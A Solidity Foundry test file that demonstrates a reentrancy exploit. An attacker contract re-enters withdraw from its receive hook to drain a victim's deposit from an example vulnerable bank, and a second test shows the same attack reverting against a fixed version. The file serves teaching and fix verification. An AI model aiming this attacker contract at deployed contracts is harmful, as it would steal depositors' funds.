// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {PoCBase} from "poc-kit/PoCBase.sol";
import {EtherBank} from "poc-kit/examples/reentrancy/EtherBank.sol";
import {EtherBankFixed} from "poc-kit/examples/reentrancy/EtherBankFixed.sol";

interface IBank {
    function deposit() external payable;
    function withdraw() external;
}

/// @notice Attacker contract: re-enters `withdraw` from its `receive` hook.
contract ReentrancyAttacker {
    IBank public immutable bank;
    address public immutable owner;

    constructor(IBank bank_) {
        bank = bank_;
        owner = msg.sender;
    }

    function attack() external payable {
        bank.deposit{value: msg.value}();
        bank.withdraw();
        (bool ok,) = owner.call{value: address(this).balance}("");
        require(ok, "payout failed");
    }

    receive() external payable {
        // Keep re-entering while the bank still holds at least one more payout.
        if (address(bank).balance >= msg.value) bank.withdraw();
    }
}

contract ReentrancyTest is PoCBase {
    uint256 internal constant VICTIM_DEPOSIT = 10 ether;
    uint256 internal constant ATTACKER_STAKE = 1 ether;

    function _setUpBank(IBank bank) internal {
        fund(NATIVE, victim, VICTIM_DEPOSIT);
        vm.prank(victim);
        bank.deposit{value: VICTIM_DEPOSIT}();
        fund(NATIVE, attacker, ATTACKER_STAKE);
    }

    /// @notice The vulnerable bank is drained of the victim's deposit.
    function test_exploit_drainsVulnerableBank() public {
        IBank bank = IBank(address(new EtherBank()));
        _setUpBank(bank);

        snapshot(NATIVE, attacker);
        snapshot(NATIVE, address(bank));

        vm.startPrank(attacker);
        ReentrancyAttacker exploit = new ReentrancyAttacker(bank);
        exploit.attack{value: ATTACKER_STAKE}();
        vm.stopPrank();

        logDelta("attacker", NATIVE, attacker);
        logDelta("bank", NATIVE, address(bank));

        assertGainAtLeast(NATIVE, attacker, VICTIM_DEPOSIT);
        assertEq(address(bank).balance, 0, "bank should be empty");
    }

    /// @notice The same attack reverts against the fixed bank, and nobody loses funds.
    function test_fix_blocksReentrancy() public {
        IBank bank = IBank(address(new EtherBankFixed()));
        _setUpBank(bank);

        vm.startPrank(attacker);
        ReentrancyAttacker exploit = new ReentrancyAttacker(bank);
        vm.expectRevert(bytes("transfer failed"));
        exploit.attack{value: ATTACKER_STAKE}();
        vm.stopPrank();

        assertEq(address(bank).balance, VICTIM_DEPOSIT, "victim funds must stay in the bank");
    }
}
